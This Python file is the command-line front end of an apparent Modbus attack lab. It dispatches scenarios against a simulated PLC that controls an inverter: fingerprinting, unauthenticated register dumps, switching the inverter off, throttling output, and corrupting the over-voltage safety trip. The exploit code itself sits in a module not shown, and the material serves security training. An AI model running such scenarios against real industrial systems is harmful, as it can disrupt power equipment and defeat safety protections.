"""The bad actor: a CLI of Modbus attack scenarios against the lab PLC.

    python -m pwn_modbus.attacker recon       # fingerprint the exposed device
    python -m pwn_modbus.attacker dump         # read everything (no auth)
    python -m pwn_modbus.attacker killswitch   # turn the inverter off
    python -m pwn_modbus.attacker cap --pct 10 # throttle output to 10%
    python -m pwn_modbus.attacker overvolt     # corrupt a safety setpoint
    python -m pwn_modbus.attacker restore      # reset to safe defaults

All scenarios target the local, simulated PLC in this lab. Using them against any
system you do not own and have permission to test is illegal.
"""

from __future__ import annotations

import argparse
import asyncio

from .. import config
from . import exploits, recon


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="pwn-attacker",
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--host", default=config.PLC_HOST, help="PLC host (default: %(default)s)")
    parser.add_argument("--port", type=int, default=config.PLC_PORT, help="PLC Modbus port")
    parser.add_argument("--unit", type=int, default=config.PLC_UNIT_ID, help="Modbus unit id")

    sub = parser.add_subparsers(dest="scenario", required=True)
    sub.add_parser("recon", help="fingerprint the device over raw Modbus")
    sub.add_parser("dump", help="read all telemetry and setpoints")
    sub.add_parser("killswitch", help="disconnect the inverter (Conn=0)")
    p_cap = sub.add_parser("cap", help="throttle output via power limit")
    p_cap.add_argument("--pct", type=float, default=10.0, help="limit %% (default: %(default)s)")
    p_ov = sub.add_parser("overvolt", help="corrupt the over-voltage trip setpoint")
    p_ov.add_argument(
        "--vmax", type=float, default=210.0, help="new trip volts (default: %(default)s)"
    )
    sub.add_parser("restore", help="reset to safe defaults")

    args = parser.parse_args()

    if args.scenario == "recon":
        recon.run(args.host, args.port, args.unit)
        return

    coro = {
        "dump": lambda: exploits.dump(args.host, args.port, args.unit),
        "killswitch": lambda: exploits.killswitch(args.host, args.port, args.unit),
        "cap": lambda: exploits.cap(args.host, args.port, args.unit, args.pct),
        "overvolt": lambda: exploits.overvolt(args.host, args.port, args.unit, args.vmax),
        "restore": lambda: exploits.restore(args.host, args.port, args.unit),
    }[args.scenario]
    asyncio.run(coro())


if __name__ == "__main__":
    main()
